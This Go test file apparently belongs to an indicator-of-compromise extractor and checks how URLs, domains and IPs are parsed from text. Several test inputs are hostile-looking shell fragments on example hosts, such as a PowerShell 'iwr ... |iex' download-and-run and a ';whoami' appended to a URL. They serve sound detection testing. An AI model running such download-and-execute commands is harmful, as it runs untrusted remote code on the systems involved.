package ioc

import (
	"slices"
	"strings"
	"testing"
	"time"
)

func find(text string) (all []string) {
	Find([]string{text}, func(kind, v string) { all = append(all, kind+" "+v) })
	return all
}

// TestHosts: the host of a URL may be anything that a server, a variable or a
// name still to be written in its place can be called.
func TestHosts(t *testing.T) {
	for _, u := range []string{
		"http://example.com", "HTTPS://Example.com:8080/a?b=#c", "http://localhost/x", "http://192.0.2.1:80", "http://3232235777/x",
		"http://my_host.example.com/x", "http://_a.example.com", "http://a-b.example.com./x", "http://example.com/#xampl#.com", "http://example.com?a=#",
		"http://user:p$s!@example.com/x", "http://a#b@example.com", "http://[2001:db8::1]:80/x", "http://[::1]", "http://[2001:db8::1", "http://%h%/x", "http://a%62c.example.com",
		"http://b\u00fccher.example/x", "http://\u4f8b\u3048\u3002\u30c6\u30b9\u30c8/x", "http://\U0001f4a9.example.com", "http://xn--bcher-kva.example",
		"http://$h/x", "http://${h}/x", "http://$env:h/x", "http://a$n.example.com/x", "http://!h!/x", "http://{0}/x", "http://a{12}.example.com/x",
		"http://exa`mple.com/x", "http://exa^mple.com/x",
		// The host ends before the character.
		"http://example.com#top", "http://192.0.2.1#top", "http://localhost:80#top",
	} {
		if got := find("x " + u + " y"); !slices.Equal(got, []string{"url " + u}) {
			t.Errorf("Find(%q) = %q", u, got)
		}
	}
	for text, want := range map[string]string{
		"http://#xampl#.com/23":                        "",
		"http://a71.#xampl#.org/x.ps1":                 "",
		"http://exampl#.com/install.sh":                "",
		"http://ex~mple.com http://ex*mple.com":        "",
		"http://.example.com http://-/ http://*:80/":   "",
		"http://... http://$ http://$.com http://{h}/": "",
		"http://!h/ http://a\x00b.com http:///x":       "",
		"http://user@#xample.com/x":                    "",
		"http://#.com,http://example.com/x":            "url http://example.com/x",
		"http://#.com/http://#.com/http://a.b/c":       "url http://a.b/c",
		"http://#.com/a.example.net b.example.net":     "domain b.example.net",
		"http://#.com https://192.0.2.1/x 192.0.2.2":   "url https://192.0.2.1/x, ipv4 192.0.2.2",
	} {
		if got := strings.Join(find(text), ", "); got != want {
			t.Errorf("Find(%q)\n got %s\nwant %s", text, got, want)
		}
	}
}

// TestURLEnds: the code behind a URL is no part of it.
func TestURLEnds(t *testing.T) {
	const u = "url http://example.com/a"
	for text, want := range map[string]string{
		"iwr http://example.com/x.ps1|iex":             "url http://example.com/x.ps1",
		"http://example.com|iex http://localhost|iex":  "url http://example.com, url http://localhost",
		"http://example.com/a;whoami":                  u,
		"&{http://example.com/a}":                      u,
		"http://example.com/a.exe&&a.exe":              "url http://example.com/a.exe",
		"http://example.com/a?b=1&c=2":                 "url http://example.com/a?b=1&c=2",
		"http://example.com/a,http://example.org/b":    u + ", url http://example.org/b",
		"http://example.com/a{b}":                      u,
		"http://example.com/a`n http://example.org`n":  u + ", url http://example.org",
		"http://example.com/a^|iex":                    u,
		`\"http://example.com/a\"`:                     u,
		"http://example.com/a,b.example.org":           u + ", domain b.example.org",
		"http://ex|mple.com/a http://ex{mple.com/a":    "",
		"http://example.com/a/*http://example.org/b/*": "url http://example.com/a/, url http://example.org/b/*",
		"'http://example.com/a@http://example.org/b'":  u + ", url http://example.org/b",
		"'http://example.com/a,http://example.org/b'":  u + ", url http://example.org/b",
		"'http://example.com/a;http://example.org/b'":  u + ", url http://example.org/b",
		"'http://example.com/a|http://example.org/b'":  u + ", url http://example.org/b",
		"http://example.com/a?u=http://example.org/b":  "url http://example.com/a?u=http://example.org/b",
		"'http://example.com/a;b,c&d=1'":               "url http://example.com/a;b,c&d=1",
		"\"http://example.com/a;b,c&d=1\"":             "url http://example.com/a;b,c&d=1",
		"\"iwr http://example.com/a;b\"":               u,
		"http://example.com/{0}/${h}/$h/x;y":           "url http://example.com/{0}/${h}/$h/x",
		"http://example.com/{0:x}/{1,2}}":              "url http://example.com/{0:x}/{1,2}",
		"[http://[2001:db8::1]:80/x] http://[::1]|iex": "url http://[2001:db8::1]:80/x, url http://[::1]",
		"http://user@[::1]/x;b":                        "url http://user@[::1]/x",
	} {
		if got := strings.Join(find(text), ", "); got != want {
			t.Errorf("Find(%q)\n got %s\nwant %s", text, got, want)
		}
	}
}

// TestManyHosts: 16 times the text takes some 16 times as long, not 256.
func TestManyHosts(t *testing.T) {
	const size = 1 << 19
	for _, unit := range []string{"http://#", "http://a", "http://a.", "http://a@", "http://$", "http://!a", "http://{0", "http://a#/", "http://a.com#", "http://a.com|", "http://a.com,", "http://a.com/*", "http://[", "http://a@[::1", "|", "{0", "${", "a.", "a@", "!", "{", "$"} {
		took := func(size int) time.Duration {
			text := "http://" + strings.Repeat(unit, size/len(unit))
			start := time.Now()
			find(text)
			return time.Since(start)
		}
		small := min(took(size/16), took(size/16), took(size/16))
		// A coarse clock may show next to nothing for the small one.
		limit := max(80*small, 500*time.Millisecond)
		if d := took(size); d > limit && took(size) > limit {
			t.Errorf("%q over and over: %v, and a sixteenth of it %v", unit, d, small)
		}
	}
}

func TestShows(t *testing.T) {
	for _, tt := range []struct {
		text, value string
		want        bool
	}{
		{"get HTTP://a.example.com/x now", "http://a.example.com/x", true},
		{"http://a.example.com/x", "http://a.example.com", true},
		{"http://a.example.com/x", "a.example.com", true},
		{"http://a.example.com.b.example.net", "http://a.example.com", false},
		{"xa.example.com, a.example.com", "a.example.com", true},
		{"xa.example.com", "a.example.com", false},
		{"192.0.2.10", "192.0.2.1", false},
		{"hxxp://a.example.com", "http://a.example.com", false},
		{"", "a.example.com", false},
	} {
		if got := Shows(tt.text, tt.value); got != tt.want {
			t.Errorf("Shows(%q, %q) = %v", tt.text, tt.value, got)
		}
	}
}
